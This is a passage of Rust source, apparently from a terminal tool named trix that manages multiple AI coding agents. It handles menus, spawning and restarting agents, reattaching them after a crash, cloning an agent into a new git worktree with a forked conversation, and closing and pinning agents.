    fn on_kept(&mut self, found: Vec<crate::offer::Found>) {
        for f in &found {
            if let Some(t) = crate::offer::kept_toast(f) {
                self.toast(t, ToastKind::Info);
            }
        }
    }

    fn on_cleaned(&mut self, done: Vec<Result<String, String>>) {
        for d in done {
            match d {
                Ok(t) => self.toast(t, ToastKind::Good),
                Err(e) => self.toast(e, ToastKind::Bad),
            }
        }
    }

    fn menu_key(&mut self, m: Menu, k: KeyEvent) {
        let items = self.menu_items(m.agent);
        if items.is_empty() {
            self.modal = None;
            return;
        }
        let last = items.len() - 1;
        let at = items.iter().position(|&i| i == m.sel).unwrap_or(0);
        // An item's own key works here too, and the menu key closes it.
        if let Some((action, _)) = self.config.keys.lookup(&k) {
            if action == Action::Menu {
                self.modal = None;
            } else if let Some(&item) = items.iter().find(|i| i.action() == Some(action)) {
                self.run_menu(m.agent, item);
            }
            return;
        }
        // Letters only as themselves: ctrl+c is "go away", not Close.
        let plain = !k.modifiers.intersects(KeyModifiers::CONTROL | KeyModifiers::ALT);
        let ctrl = k.modifiers.contains(KeyModifiers::CONTROL);
        let sel = match k.code {
            KeyCode::Esc => {
                self.modal = None;
                return;
            }
            KeyCode::Char('c' | 'g') if ctrl => {
                self.modal = None;
                return;
            }
            KeyCode::Up | KeyCode::BackTab => at.checked_sub(1).unwrap_or(last),
            KeyCode::Char('k') if plain => at.checked_sub(1).unwrap_or(last),
            KeyCode::Down | KeyCode::Tab => if at >= last { 0 } else { at + 1 },
            KeyCode::Char('j') if plain => if at >= last { 0 } else { at + 1 },
            KeyCode::Home => 0,
            KeyCode::End => last,
            KeyCode::Enter => {
                self.run_menu(m.agent, items[at]);
                return;
            }
            KeyCode::Char(' ') if plain => {
                self.run_menu(m.agent, items[at]);
                return;
            }
            KeyCode::Char(c) if plain => {
                if let Some(&item) = items.iter().find(|i| i.letter() == c.to_ascii_lowercase()) {
                    self.run_menu(m.agent, item);
                }
                return;
            }
            _ => return,
        };
        self.modal = Some(Modal::Menu(Menu { sel: items[sel], ..m }));
    }

    /// The mouse while a menu is open: pick, point, or click away.
    fn menu_mouse(&mut self, m: Menu, e: MouseEvent) {
        let (x, y) = (e.column, e.row);
        let inside = |r: &Rect| x >= r.x && x < r.x + r.width && y >= r.y && y < r.y + r.height;
        let under = self.hits.menu_items.iter().position(|(r, _)| inside(r));
        match e.kind {
            MouseEventKind::Down(MouseButton::Left) => {
                if let Some(i) = under {
                    let item = self.hits.menu_items[i].1;
                    self.run_menu(m.agent, item);
                } else if !self.hits.menu.is_some_and(|r| inside(&r)) {
                    self.modal = None;
                    self.dirty = true;
                }
            }
            // Right-click elsewhere: that agent's menu there, or none.
            MouseEventKind::Down(MouseButton::Right) if !self.hits.menu.is_some_and(|r| inside(&r)) => {
                self.modal = None;
                self.dirty = true;
                self.on_mouse(e);
            }
            MouseEventKind::Moved => {
                if let Some(sel) = under.map(|i| self.hits.menu_items[i].1).filter(|&i| i != m.sel) {
                    self.modal = Some(Modal::Menu(Menu { sel, ..m }));
                    self.dirty = true;
                }
            }
            _ => {}
        }
    }

    /// Where a thread sends what it found back to the loop.
    pub fn sender(&self) -> Sender<AppEvent> {
        self.tx.clone()
    }

    pub fn toast(&mut self, text: impl Into<String>, kind: ToastKind) {
        self.toast = Some(Toast { text: text.into(), kind, at: Instant::now() });
        self.dirty = true;
    }

    /// When the picture next changes on its own: the next spinner step (every
    /// 90 ms), the next blink of a "needs you" glyph (every 540 ms), a toast
    /// fading. `None` when nothing moves. Frames are numbered from `started`
    /// (see `ui::frame_no`), so these are exact.
    pub fn next_frame_change(&self) -> Option<Instant> {
        const STEP: u128 = 90;
        let ms = self.started.elapsed().as_millis();
        let at = |n: u128| self.started + Duration::from_millis((n + 1) as u64);
        let spin = self.agents.iter().any(|a| matches!(a.state, State::Working | State::Starting));
        let blink = self.agents.iter().any(|a| a.state == State::Blocked);
        let mut next: Option<Instant> = None;
        let mut take = |t: Instant| next = Some(next.map_or(t, |n: Instant| n.min(t)));
        if spin {
            take(at((ms / STEP + 1) * STEP));
        } else if blink {
            take(at((ms / (6 * STEP) + 1) * 6 * STEP));
        }
        // The strip's drop-in, step by step.
        if let Some((_, since)) = self.strip
            && let Some(step) = crate::ui::next_strip_step(since.elapsed())
        {
            take(since + step);
        }
        if let Some(t) = &self.toast {
            let fade = t.at + Duration::from_millis(3200);
            if Instant::now() < fade {
                take(fade + Duration::from_millis(1));
            }
        }
        next
    }

    // ───────────────────────────── spawning ─────────────────────────────

    pub fn open_new(&mut self) {
        let dir = self
            .focused()
            .map(|a| a.live_cwd())
            .unwrap_or_else(|| self.start_dir.clone());
        let new = &self.config.new;
        let prefs = state::load_prefs();
        let kind = new.agent.or_else(|| prefs.last_agent.and_then(|k| Kind::from_label(&k))).unwrap_or(Kind::Claude);
        // The focused agent's folder is in the field: the others' first.
        let open: Vec<PathBuf> = self.agents.iter().filter(|a| a.state != State::Exited).map(|a| a.live_cwd()).collect();
        let proposals = crate::folders::proposals(&dir, &open, &prefs.recent_dirs);
        let mut f = NewForm {
            kind,
            main: new.kinds.clone(),
            more: false,
            field: 0,
            top: Default::default(),
            name: TextInput::default(),
            name_touched: false,
            dir: TextInput::new(&tilde(&dir)),
            folders: Folders::new(dir.clone(), proposals, &tilde(&dir)),
            prompt: TextInput::default(),
            worktree: new.worktree,
            args: TextInput::default(),
            error: None,
            skip_setup: false,
            create: None,
            preview: None,
            review: None,
        };
        f.name = TextInput::new(&self.unique_name(&folder_name(&dir)));
        self.modal = Some(Modal::New(f));
    }

    // A changed folder uses the same collision-free suggestion as opening
    // the form. Leave a manually entered name alone, including pasted text.
    fn folder_edited(&mut self) {
        let pending = self.pending_names();
        let Some(Modal::New(f)) = &mut self.modal else { return };
        f.folders.edited(&f.dir.text);
        if !f.name_touched {
            let base = folder_name(&f.folders.resolve(&f.dir.text));
            f.name = TextInput::new(&unique_with(&self.agents, &pending, &base));
        }
    }

    pub fn unique_name(&self, base: &str) -> String {
        unique_with(&self.agents, &self.pending_names(), base)
    }

    pub fn spawn(&mut self, spec: Spawn) -> anyhow::Result<()> {
        self.spawn_as(clone_spec(&spec), spec).map(|_| ())
    }

    /// Start an agent without taking the human's focus off what they're
    /// looking at (`trix spawn`).
    pub fn spawn_quiet(&mut self, spec: Spawn) -> anyhow::Result<u32> {
        let id = self.start(clone_spec(&spec), spec)?;
        if self.agents.len() == 1 {
            self.set_focus(0);
        }
        self.dirty = true;
        Ok(id)
    }

    /// Run `run`, but remember `keep` as what Enter-to-restart launches.
    fn spawn_as(&mut self, run: Spawn, keep: Spawn) -> anyhow::Result<u32> {
        let id = self.start(run, keep)?;
        self.set_focus(self.agents.len() - 1);
        Ok(id)
    }

    fn start(&mut self, run: Spawn, keep: Spawn) -> anyhow::Result<u32> {
        self.start_all(vec![(run, keep)]).pop().expect("an answer for each agent")
    }

    /// `start` for each (run, keep), in order, with their holders all coming
    /// up at once: each takes a few milliseconds to, more with many programs
    /// starting beside it, and a restore of many mustn't wait for each in
    /// turn. The agents' ids, or why each didn't start, in the same order.
    fn start_all(&mut self, wanted: Vec<(Spawn, Spawn)>) -> Vec<anyhow::Result<u32>> {
        let mut planned = Vec::with_capacity(wanted.len());
        for (mut run, mut keep) in wanted {
            // Every way in (a form, `trix spawn`, a layout, a restore) gets the
            // worktree's ports, and the same ones it had.
            if run.runtime.ports.is_none() {
                run.runtime.ports = crate::worktree::lease(&run.cwd, &self.config.worktree, None);
                if let Some(w) = crate::worktree::no_ports(&run.cwd, &self.config.worktree, run.runtime.ports) {
                    self.toast(format!("{}: {w}", run.name), ToastKind::Bad);
                }
            }
            keep.runtime = run.runtime.clone();
            // One from before trix locked its worktrees gets locked now.
            crate::worktree::lock_in_background(&run.cwd);
            let id = self.next_id;
            self.next_id += 1;
            let plan = Agent::plan(id, run, self.pane_size, self.tx.clone(), &self.socket, &self.integrations, &self.exe, self.holders);
            planned.push(plan.map(|p| (id, p, keep)));
        }
        let launched = launch_all(&self.exe, &planned.iter().map(|p| p.as_ref().ok().map(|(_, p, _)| p)).collect::<Vec<_>>());
        let mut ids = Vec::with_capacity(planned.len());
        for (plan, launched) in planned.into_iter().zip(launched) {
            ids.push(plan.and_then(|(id, p, keep)| {
                let mut agent = p.finish(launched)?;
                agent.number = self.next_number();
                self.agents.push(agent);
                self.specs.insert(id, keep);
                Ok(id)
            }));
        }
        if ids.iter().any(Result::is_ok) {
            self.sync_git_targets();
            self.sync_holders();
            // They started without yours: say why, rather than leave you guessing.
            if let Err(e) = crate::instructions::user() {
                self.toast(e, ToastKind::Bad);
            }
        }
        ids
    }

    /// Put back the agents whose holders outlived the last server (a crash,
    /// a `kill -9`): their programs never stopped, and their screens come
    /// back from the output the holders kept. Saved agents they cover are
    /// dropped from the restore offer. How many came back.
    pub fn reattach(&mut self) -> usize {
        self.reattach_from(crate::holder::discover(crate::session::name()))
    }

    /// `reattach`, to the holders at these sockets: (agent id, socket).
    fn reattach_from(&mut self, holders: Vec<(u32, PathBuf)>) -> usize {
        let mut wanted = Vec::new();
        for (id, path) in holders {
            // Every id a holder has is taken, whether or not it comes back
            // now: a new agent with it would get its hooks, and hide it.
            self.next_id = self.next_id.max(id.saturating_add(1));
            // A holder this server has already (ids are unique per session).
            if !self.agents.iter().any(|a| a.id == id) {
                wanted.push((id, path));
            }
        }
        /// A holder attached: put back, or one not to take on.
        enum Back {
            Replayed(Box<crate::agent::Replayed>),
            Skipped(crate::holder::Hello),
        }
        // Its socket names a hash of the session; the holder, all of it.
        let theirs = |h: &crate::holder::Hello| !h.session.is_empty() && h.session != crate::session::name();
        // Attached and their screens rebuilt all at once: each can be
        // megabytes of output to read.
        let tx = &self.tx;
        let attached = in_parallel(&wanted, terminal_threads(), |(id, path)| {
            crate::holder::attach(path).map(|att| {
                if theirs(&att.hello) || !att.hello.compatible() { Back::Skipped(att.hello) } else { Back::Replayed(Box::new(crate::agent::Replayed::new(*id, att, tx.clone()))) }
            })
        });
        let mut found = Vec::new();
        for ((id, path), res) in wanted.into_iter().zip(attached) {
            match res {
                Ok(Back::Skipped(hello)) if theirs(&hello) => {}
                // From a newer trix: left running, for that one to collect.
                Ok(Back::Skipped(hello)) => {
                    let msg = format!(
                        "agent {id} runs under a newer trix (holder protocol {}, this one speaks {}): left running; open it with that trix, or `trix kill` stops it",
                        hello.protocol(),
                        crate::holder::PROTOCOL
                    );
                    eprintln!("trix: {msg}");
                    self.toast(&msg, ToastKind::Info);
                }
                Ok(Back::Replayed(r)) => {
                    if r.hello.dropped > 0 {
                        eprintln!("trix: agent {id}: replaying {} bytes of output, {} older ones dropped", r.bytes, r.hello.dropped);
                    }
                    let meta: crate::agent::Meta = serde_json::from_str(&r.hello.meta).unwrap_or_default();
                    found.push((id, meta, r));
                }
                Err(e) => eprintln!("trix: could not reattach {}: {e}", path.display()),
            }
        }
        found.sort_by_key(|(id, m, _)| (m.pos, *id));
        // Reserve saved bound numbers before handing out new ones so an older
        // holder (`number == 0`) earlier in `pos` order cannot steal a later
        // holder's saved number.
        let mut used: std::collections::HashSet<usize> = (0..self.agents.len()).map(|i| self.agent_number(i)).collect();
        let mut assigned = Vec::with_capacity(found.len());
        for (_, meta, _) in &found {
            if meta.number > 0 && used.insert(meta.number) {
                assigned.push(Some(meta.number));
            } else {
                assigned.push(None);
            }
        }
        let mut focus = None;
        let n = found.len();
        for ((id, meta, r), saved_num) in found.into_iter().zip(assigned) {
            // Notes from a newer trix, or none: still a terminal worth having.
            let kind = Kind::from_label(&meta.kind).unwrap_or(Kind::Custom);
            let base = if meta.name.is_empty() { kind.label() } else { meta.name.as_str() };
            let name = self.unique_name(base);
            let mut agent = Agent::reattach_replayed(kind, name, &meta, *r);
            agent.number = saved_num.unwrap_or_else(|| {
                let num = (1..).find(|n| !used.contains(n)).unwrap();
                used.insert(num);
                num
            });
            // A setup that hadn't finished comes back with what it was for.
            let setup = meta.pending_setup().cloned();
            let prompt = setup.as_ref().and(meta.first_prompt.clone());
            let runtime = crate::worktree::Runtime { ports: None, setup };
            let spec = Spawn { kind, name: agent.name.clone(), cwd: meta.cwd.clone(), command: meta.command.clone(), prompt, branch_note: None, resume: None, fork: false, runtime };
            if meta.parked && agent.state == State::Exited {
                self.parked.insert(id);
            }
            self.specs.insert(id, spec);
            self.agents.push(agent);
            self.next_id = self.next_id.max(id.saturating_add(1));
            if meta.focused {
                focus = Some(self.agents.len() - 1);
            }
        }
        if n == 0 {
            return 0;
        }
        for i in 0..self.agents.len() {
            if self.parked.contains(&self.agents[i].id) {
                self.agents[i].activity = "restored · enter to start".into();
            }
        }
        self.set_focus(focus.unwrap_or(0));
        let names: Vec<String> = self.agents.iter().map(|a| a.name.clone()).collect();
        if let Some(p) = &mut self.pending_restore {
            let focused = p.agents.get(p.focus).filter(|s| !names.contains(&s.name)).map(|s| s.name.clone());
            p.agents.retain(|s| !names.contains(&s.name));
            p.focus = focused.and_then(|f| p.agents.iter().position(|s| s.name == f)).unwrap_or(0);
            if p.agents.is_empty() {
                self.pending_restore = None;
            }
        }
        self.sync_git_targets();
        self.sync_holders();
        self.dirty = true;
        n
    }

    /// Tell each agent's holder what a new server would need to put it back
    /// (`agent::Meta`), when that changed.
    pub fn sync_holders(&mut self) {
        let focus = self.focus;
        for (i, a) in self.agents.iter_mut().enumerate() {
            if a.holder.is_none() {
                continue;
            }
            let command = self.specs.get(&a.id).and_then(|s| s.command.clone());
            let mut meta = a.meta(i, i == focus, command, self.parked.contains(&a.id));
            if a.installing.is_some()
                && let Some(spec) = self.specs.get(&a.id)
            {
                meta.setup = spec.runtime.setup.clone();
                meta.first_prompt = spec.runtime.setup.as_ref().and(spec.prompt.clone());
            }
            a.send_meta(&meta);
        }
    }

    fn launch_form(&mut self) {
        let pending = self.pending_names();
        let Some(Modal::New(f)) = &mut self.modal else { return };
        // The previous frame may describe another folder, name or mode.
        // Never accept an edit followed by Enter before its preview is drawn.
        if self.dialog_hidden.get() || f.review.is_some() || !matches!(f.destination(), Some(Ok(_))) {
            return;
        }
        let kind = f.kind;
        // A relative path starts where the form opened, as its completions do.
        let mut cwd = f.folders.resolve(&f.dir.text);
        let mut chosen = cwd.clone();
        if f.dir.text.trim().is_empty() {
            f.error = Some("folder not found: ".into());
            return;
        }
        if !cwd.is_dir() {
            // A file (or broken symlink) there can't become a folder: say so, offer nothing.
            if cwd.symlink_metadata().is_ok() {
                f.error = Some(format!("not a folder: {}", f.dir.text));
                return;
            }
            if f.worktree {
                // Editing Folder from `<repo>/.trix/worktrees/<old>` to `<repo>/.trix/worktrees/<new>`
                // means creating that worktree in `<repo>`, not an empty plain folder there first.
                if let Some(repo) = worktree_repo(&cwd) {
                    cwd = repo.clone();
                    chosen = repo;
                } else {
                    f.error = Some(format!("folder not found: {} — worktree needs an existing git repository", f.dir.text));
                    return;
                }
            } else {
                if f.create.as_ref() != Some(&cwd) {
                    f.error = Some(format!("folder not found: {} · enter again to create it", f.dir.text));
                    f.create = Some(cwd);
                    return;
                }
                f.create = None;
                if let Err(e) = std::fs::create_dir_all(&cwd) {
                    f.error = Some(format!("could not create {}: {e}", f.dir.text));
                    return;
                }
            }
        }
        if kind == Kind::Custom && f.args.text.trim().is_empty() {
            f.error = Some("custom agents need a command".into());
            f.field = 5;
            return;
        }
        if kind == Kind::Custom && !f.prompt.text.trim().is_empty() {
            f.error = Some("a custom command takes no prompt: put it in Args, or send it once it runs".into());
            f.field = 3;
            return;
        }
        let typed = f.name.text.trim().to_string();
        // A name you typed must be free; a suggested one is made unique.
        let name = if f.name_touched && !typed.is_empty() {
            if only_digits(&typed) {
                f.error = Some("a name can't be only digits: it would read as an agent number".into());
                f.field = 2;
                return;
            }
            if pending.contains(&typed) || self.agents.iter().any(|a| a.name == typed) {
                f.error = Some(format!("there is already an agent named '{typed}'"));
                f.field = 2;
                return;
            }
            typed
        } else {
            let base = if typed.is_empty() { "agent".to_string() } else { typed };
            let available = unique_with(&self.agents, &pending, &base);
            // A peer can claim a suggestion after the form was drawn, even
            // while the setup trust prompt is open. Never change trees silently.
            if f.worktree && available != base {
                // Regenerate from the folder so web-2 advances to web-3.
                let suggestion = if f.name_touched {
                    available
                } else {
                    unique_with(&self.agents, &pending, &folder_name(&f.folders.resolve(&f.dir.text)))
                };
                f.name = TextInput::new(&suggestion);
                f.field = 2;
                f.review = Some(DestinationChange::NameTaken);
                self.dialog_hidden.set(true);
                return;
            }
            available
        };
        let spec = Spawn {
            kind,
            name,
            cwd,
            command: Some(f.args.text.clone()).filter(|s| !s.trim().is_empty()),
            prompt: Some(f.prompt.text.clone()).filter(|s| !s.trim().is_empty()),
            branch_note: None,
            resume: None,
            fork: false,
            runtime: Default::default(),
        };
        if f.worktree {
            let Some(Modal::New(form)) = self.modal.replace(Modal::Preparing(spec.name.clone())) else { return };
            self.queue_checkout(spec, checkout::Origin::Form(Box::new(form), chosen));
        } else {
            self.modal = None;
            self.start_form(spec, &chosen, None);
        }
    }

    fn start_form(&mut self, spec: Spawn, chosen: &Path, warning: Option<String>) -> bool {
        let kind = spec.kind;
        let result = self.spawn(spec);
        let started = result.is_ok();
        match result {
            Ok(_) => self.remember_launch(kind, chosen),
            Err(e) => self.toast(format!("could not start: {e}"), ToastKind::Bad),
        }
        if let Some(w) = warning {
            self.toast(w, ToastKind::Bad);
        }
        started
    }

    /// What alt+n started last: the kind, for `[new] agent = "last"`, and
    /// the folder (the one chosen, not the worktree made in it), for the
    /// form to propose.
    fn remember_launch(&mut self, kind: Kind, dir: &Path) {
        let res = state::update_prefs(|prefs| {
            prefs.last_agent = Some(kind.label().into());
            prefs.used_dir(dir);
        });
        if let Err(e) = res {
            self.toast(format!("couldn't remember the agent you started: {e}"), ToastKind::Bad);
        }
    }

    fn restart(&mut self, idx: usize) {
        let old_id = self.agents[idx].id;
        let Some(mut spec) = self.specs.remove(&old_id) else { return };
        // A setup that failed never got to the agent: Enter tries it again,
        // and the first prompt is still to come.
        if !(spec.runtime.setup.is_some() && self.agents[idx].installing.is_some()) {
            spec.prompt = None;
            spec.runtime.setup = None;
        }
        // It passed, and what failed came after it (`trix install`): only
        // that runs again, and the prompt is still to come.
        if spec.runtime.setup.as_ref().is_some_and(crate::worktree::Setup::finished) {
            spec.runtime.setup = None;
        }
        spec.resume = None;
        spec.fork = false;
        // Reattached after a crash, it has no record of them.
        if spec.runtime.ports.is_none() {
            spec.runtime.ports = crate::worktree::lease(&spec.cwd, &self.config.worktree, None);
        }
        let no_ports = crate::worktree::no_ports(&spec.cwd, &self.config.worktree, spec.runtime.ports);
        crate::worktree::lock_in_background(&spec.cwd);
        self.parked.remove(&old_id);
        // A fresh id, so late hook / exit events from the old process can't
        // land on the new one.
        let id = self.next_id;
        self.next_id += 1;
        let size = self.agents[idx].size;
        let number = self.agents[idx].number;
        let pinned = self.agents[idx].pinned;
        let family = self.agents[idx].family.clone();
        let managed_by = self.agents[idx].managed_by.clone();
        match Agent::spawn_in(id, clone_spec(&spec), size, self.tx.clone(), &self.socket, &self.integrations, &self.exe, self.holders) {
            Ok(mut a) => {
                a.number = number;
                a.pinned = pinned;
                a.family = family;
                a.managed_by = managed_by;
                crate::usage::merge(&mut self.closed_spend, &self.agents[idx].spend);
                self.agents[idx].shutdown();
                self.agents[idx] = a;
                if let Some(s) = self.selected.iter_mut().find(|s| **s == old_id) {
                    *s = id;
                }
                crate::events::restarted(self, old_id, id);
                match no_ports {
                    Some(w) => self.toast(format!("restarted {}: {w}", spec.name), ToastKind::Bad),
                    None => self.toast(format!("restarted {}", spec.name), ToastKind::Good),
                }
                self.specs.insert(id, spec);
                self.sync_git_targets();
                // A crash from here on still knows what's pending.
                self.sync_holders();
            }
            Err(e) => {
                self.specs.insert(old_id, spec);
                self.toast(format!("restart failed: {e}"), ToastKind::Bad);
            }
        }
    }

    /// Another agent like this one: the same kind, flags and repo, in a new
    /// worktree that starts where its own folder is, uncommitted changes and
    /// all, and on a copy of its conversation where the agent can fork one
    /// (`Kind::forks`). A folder outside git is shared instead. The
    /// original isn't touched.
    pub fn clone_agent(&mut self, id: u32) {
        let Some(i) = self.index_of(id) else { return };
        let Some(spec) = self.specs.get(&id).map(clone_spec) else { return };
        let a = &self.agents[i];
        let (kind, of, session, transcript) = (a.kind, a.name.clone(), a.session.clone(), a.transcript.clone());
        // A clone of a clone is numbered after the first original.
        let family = a.family.clone().unwrap_or_else(|| of.clone());
        let mut skipped = Vec::new();
        let from = spec.cwd.clone();
        let mut keep = Spawn { prompt: None, branch_note: None, resume: None, fork: false, runtime: Default::default(), ..spec };
        let mut notes = Vec::new();
        let mut warnings = Vec::new();
        match (checkout_of(&from), git(&from, &["rev-parse", "--show-toplevel"])) {
            (Some((root, _)), Some(top)) => {
                let top = PathBuf::from(top);
                let Some(head) = git(&from, &["rev-parse", "--verify", "--quiet", "HEAD"]) else {
                    self.toast(format!("can't clone {of}: its branch has no commits yet"), ToastKind::Bad);
                    return;
                };
                // `<family>-N`: a name no agent has, whose worktree and branch
                // aren't left from before, that no other session is in. The
                // clone's must be new.
                let mut others = None;
                let name = clone_name(&family, &mut skipped, |n| {
                    if self.pending_name(n) || self.agents.iter().any(|a| a.name == n) {
                        return Some(Skip::Agent);
                    }
                    let (path, branch) = worktree_target(&root, &slug(n));
                    let branch = format!("refs/heads/{branch}");
                    if path.exists() || git(&root, &["rev-parse", "--verify", "--quiet", &branch]).is_some() {
                        return Some(Skip::Leftover);
                    }
                    let others = others.get_or_insert_with(crate::worktree::others);
                    (!others.agents_in(&path).is_empty()).then_some(Skip::Elsewhere)
                });
                let repo = crate::worktree::RepoConfig::load(&from).unwrap_or_else(|e| {
                    warnings.push(e);
                    None
                });
                let (path, branch) = match make_worktree_at(&from, &slug(&name), Some(&head)) {
                    Ok((path, branch, _)) => (path, branch),
                    Err(e) => {
                        self.toast(format!("can't clone {of}: {e}"), ToastKind::Bad);
                        return;
                    }
                };
                notes.push(format!("clone of {of} · new worktree on {branch}"));
                match copy_changes(&top, &path) {
                    Ok((n, skipped)) => {
                        if n > 0 {
                            notes.push(format!("{n} uncommitted file{}", if n == 1 { "" } else { "s" }));
                        }
                        if !skipped.is_empty() {
                            let shown: Vec<&str> = skipped.iter().take(3).map(|s| s.trim_end_matches('/')).collect();
                            let more = if skipped.len() > 3 { format!(" and {} more", skipped.len() - 3) } else { String::new() };
                            warnings.push(format!("{name} didn't get {}{more}: not files it could copy", shown.join(", ")));
                        }
                    }
                    Err(e) => warnings.push(format!("{name} didn't get all of {of}'s uncommitted changes: {e}")),
                }
                let ready = crate::worktree::prepare(&path, repo.as_ref(), false, false, &self.config.worktree);
                notes.extend(ready.note);
                warnings.extend(ready.warning);
                keep.runtime = ready.runtime;
                // As deep in the new worktree as the original is in its own.
                let inside = from.strip_prefix(&top).ok().filter(|rel| !rel.as_os_str().is_empty()).map(|rel| path.join(rel)).filter(|p| p.is_dir());
                keep.cwd = inside.unwrap_or(path);
                keep.name = name;
            }
            _ => {
                keep.name = clone_name(&family, &mut skipped, |n| (self.pending_name(n) || self.agents.iter().any(|a| a.name == n)).then_some(Skip::Agent));
                notes.push(format!("clone of {of} · same folder: not a git repository"));
            }
        }
        let mut run = clone_spec(&keep);
        let mut base = None;
        match session.filter(|_| kind.forks()) {
            Some(session) => {
                let log = crate::usage::log_of(kind, transcript, Some(session.clone()));
                // Claude finds a conversation to resume under the folder it
                // starts in, and the clone's is new. What it forks is that
                // copy, so the copy is what the clone has already spent:
                // the original may still be writing its own.
                let forked = match (log, kind) {
                    (Some(log), Kind::Claude) => {
                        let dir = std::fs::canonicalize(&keep.cwd).unwrap_or_else(|_| keep.cwd.clone());
                        let to = crate::usage::claude_log_under(&dir, &session);
                        let copied = to == log || to.parent().is_some_and(|d| std::fs::create_dir_all(d).is_ok()) && std::fs::copy(&log, &to).is_ok();
                        copied.then_some(Some(to))
                    }
                    (None, Kind::Claude) => None,
                    (log, _) => Some(log),
                };
                if let Some(log) = forked {
                    run.resume = Some(session);
                    run.fork = true;
                    base = log.as_deref().map(crate::usage::spent_in);
                    notes.push("forked conversation".into());
                } else {
                    warnings.push(format!("couldn't copy {of}'s conversation: {} starts a new one", keep.name));
                }
            }
            None if kind.forks() => {}
            None => notes.push(format!("{} can't fork a conversation: new one", kind.label())),
        }
        run.branch_note = Some(notes.join(" · "));
        keep.branch_note = run.branch_note.clone();
        let name = keep.name.clone();
        let forked_from = run.resume.clone().filter(|_| run.fork);
        match self.spawn_as(run, keep) {
            Ok(new_id) => {
                if let Some(a) = self.agents.iter_mut().find(|a| a.id == new_id) {
                    a.forked_from = forked_from;
                    a.inherited = base.unwrap_or_default();
                    a.family = Some(family.clone());
                }
                // Its holder keeps them, for a server after this one.
                self.sync_holders();
                self.sync_git_targets();
                let why = skipped_note(&family, &skipped).map(|w| format!(" ({w})")).unwrap_or_default();
                self.toast(format!("cloned {of} as {name}{why}"), ToastKind::Good);
                for w in warnings {
                    self.toast(w, ToastKind::Bad);
                }
            }
            Err(e) => self.toast(format!("could not start the clone of {of}: {e}"), ToastKind::Bad),
        }
    }

    pub fn close(&mut self, id: u32) {
        if let Some(i) = self.index_of(id) {
            let a = self.agents.remove(i);
            a.shutdown();
            crate::usage::merge(&mut self.closed_spend, &a.spend);
            // The worktree's ports go back with the last agent in it.
            let folder = |s: &Self, o: &Agent| s.specs.get(&o.id).map_or(o.cwd.clone(), |x| x.cwd.clone());
            if let Some(tree) = crate::worktree::managed_root(&folder(self, &a))
                && !self.pending_dirs().any(|p| p.starts_with(&tree))
                && !self.agents.iter().any(|o| crate::worktree::managed_root(&folder(self, o)).as_ref() == Some(&tree))
            {
                crate::worktree::release(&tree);
            }
            // A menu or dialog about it has nothing left to act on.
            if matches!(self.modal, Some(Modal::Menu(Menu { agent, .. }) | Modal::Rename(agent, _) | Modal::ConfirmClose(agent, _)) if agent == id)
                || matches!(&self.modal, Some(Modal::Review(r)) if r.agent == id)
            {
                self.modal = None;
            }
            self.selected.retain(|&s| s != id);
            if let Some(Modal::ConfirmCloseMany(ids, _)) = &mut self.modal {
                ids.retain(|&s| s != id);
                if ids.is_empty() {
                    self.modal = None;
                }
            }
            self.specs.remove(&id);
            self.parked.remove(&id);
            // Nothing left for a click on its notifications to show.
            self.withdraw_notices(|x| x == About::Agent(id));
            let was_focused = i == self.focus;
            if i < self.focus {
                // Everything after it moved up one: stay on the same agent.
                self.focus -= 1;
            } else if self.focus >= self.agents.len() {
                self.focus = self.agents.len().saturating_sub(1);
            }
            // The next agent slid into the focused slot: it is the one being
            // looked at now, so it is seen, and may want to know it has focus.
            if was_focused && self.focus < self.agents.len() {
                self.mark_seen(self.focus);
                let next = &self.agents[self.focus];
                if next.term.lock().mode().contains(TermMode::FOCUS_IN_OUT) {
                    next.write(&b"\x1b[I"[..]);
                }
                self.dirty = true;
            }
            self.toast(format!("closed {}", a.name), ToastKind::Info);
            self.keep_grid_focus();
            self.sync_git_targets();
        }
    }

    /// Pin an agent to the top of the list, or unpin it. Pinned agents are
    /// the first ones in `agents`, in the order they were pinned; one that's
    /// unpinned goes right below those still pinned. The focus stays on the
    /// agent it was on.
    pub fn toggle_pin(&mut self, id: u32) {
        let Some(i) = self.index_of(id) else { return };
        let focused = self.agents.get(self.focus).map(|a| a.id);
        let pinned = self.agents.iter().filter(|a| a.pinned).count();
        let mut a = self.agents.remove(i);
        let to = if a.pinned {
            a.pinned = false;
            pinned - 1
        } else if pinned >= PIN_LIMIT {
            self.agents.insert(i, a);
            self.toast(format!("only {PIN_LIMIT} agents can be pinned: unpin one first"), ToastKind::Bad);
            return;
        } else {
            a.pinned = true;
            pinned
        };
        let msg = format!("{} {}", if a.pinned { "pinned" } else { "unpinned" }, a.name);
        self.agents.insert(to.min(self.agents.len()), a);
        if let Some(f) = focused.and_then(|f| self.index_of(f)) {
            self.focus = f;
        }
        self.toast(msg, ToastKind::Info);
        self.dirty = true;
    }

    fn sync_git_targets(&self) {
        // An exited agent's branch and diff can't change under it.
        let agents = self.agents.iter().filter(|a| a.state != State::Exited).map(|a| (a.id, a.live_cwd())).collect();
        let watched = self.out.attached();
        let mut t = self.git_targets.lock().unwrap();
        t.agents = agents;
        t.watched = watched;
        drop(t);
        // Nor its context: it keeps the last reading.
        let usage = self
            .agents
            .iter()
            .filter(|a| a.state != State::Exited)
            .map(|a| crate::usage::Target { id: a.id, kind: a.kind, transcript: a.transcript.clone(), session: a.session.clone(), since: crate::prices::now().saturating_sub(a.created.elapsed().as_secs()) })
            .collect();
        *self.usage_targets.lock().unwrap() = usage;
    }

    pub fn set_focus(&mut self, idx: usize) {
        if idx >= self.agents.len() {
            return;
        }
        let prev = self.focus;
        if prev != idx {
            if let Some(a) = self.agents.get(prev)
                && a.term.lock().mode().contains(TermMode::FOCUS_IN_OUT)
            {
                a.write(&b"\x1b[O"[..]);
            }
            let a = &self.agents[idx];
            if a.term.lock().mode().contains(TermMode::FOCUS_IN_OUT) {
                a.write(&b"\x1b[I"[..]);
            }
        }
        self.focus = idx;
        self.mark_seen(idx);
        // The grid shows the selection: an agent outside it is seen alone.
        if self.view == View::Grid && self.grid_slot(idx).is_none() {
            self.view = View::Focus;
        }
        self.dirty = true;
    }

    /// What a click on a notification about agent `id` (or about the
    /// workspace) sends back.
    fn on_click(&self, id: Option<u32>) -> Option<Box<dyn FnOnce() + Send>> {
        let tx = self.tx.clone();
        Some(Box::new(move || {
            let _ = tx.send(AppEvent::NotifyClicked(id));
        }))
    }

    /// Keep a notification about `about` that waits for its click. The one
    /// before it about the same agent is withdrawn: its news is old.
    fn keep_notice(&mut self, about: About, notice: Option<crate::platform::Notice>) {
        let Some(notice) = notice else { return };
        self.withdraw_notices(|a| a == about);
        self.notices.push((about, notice));
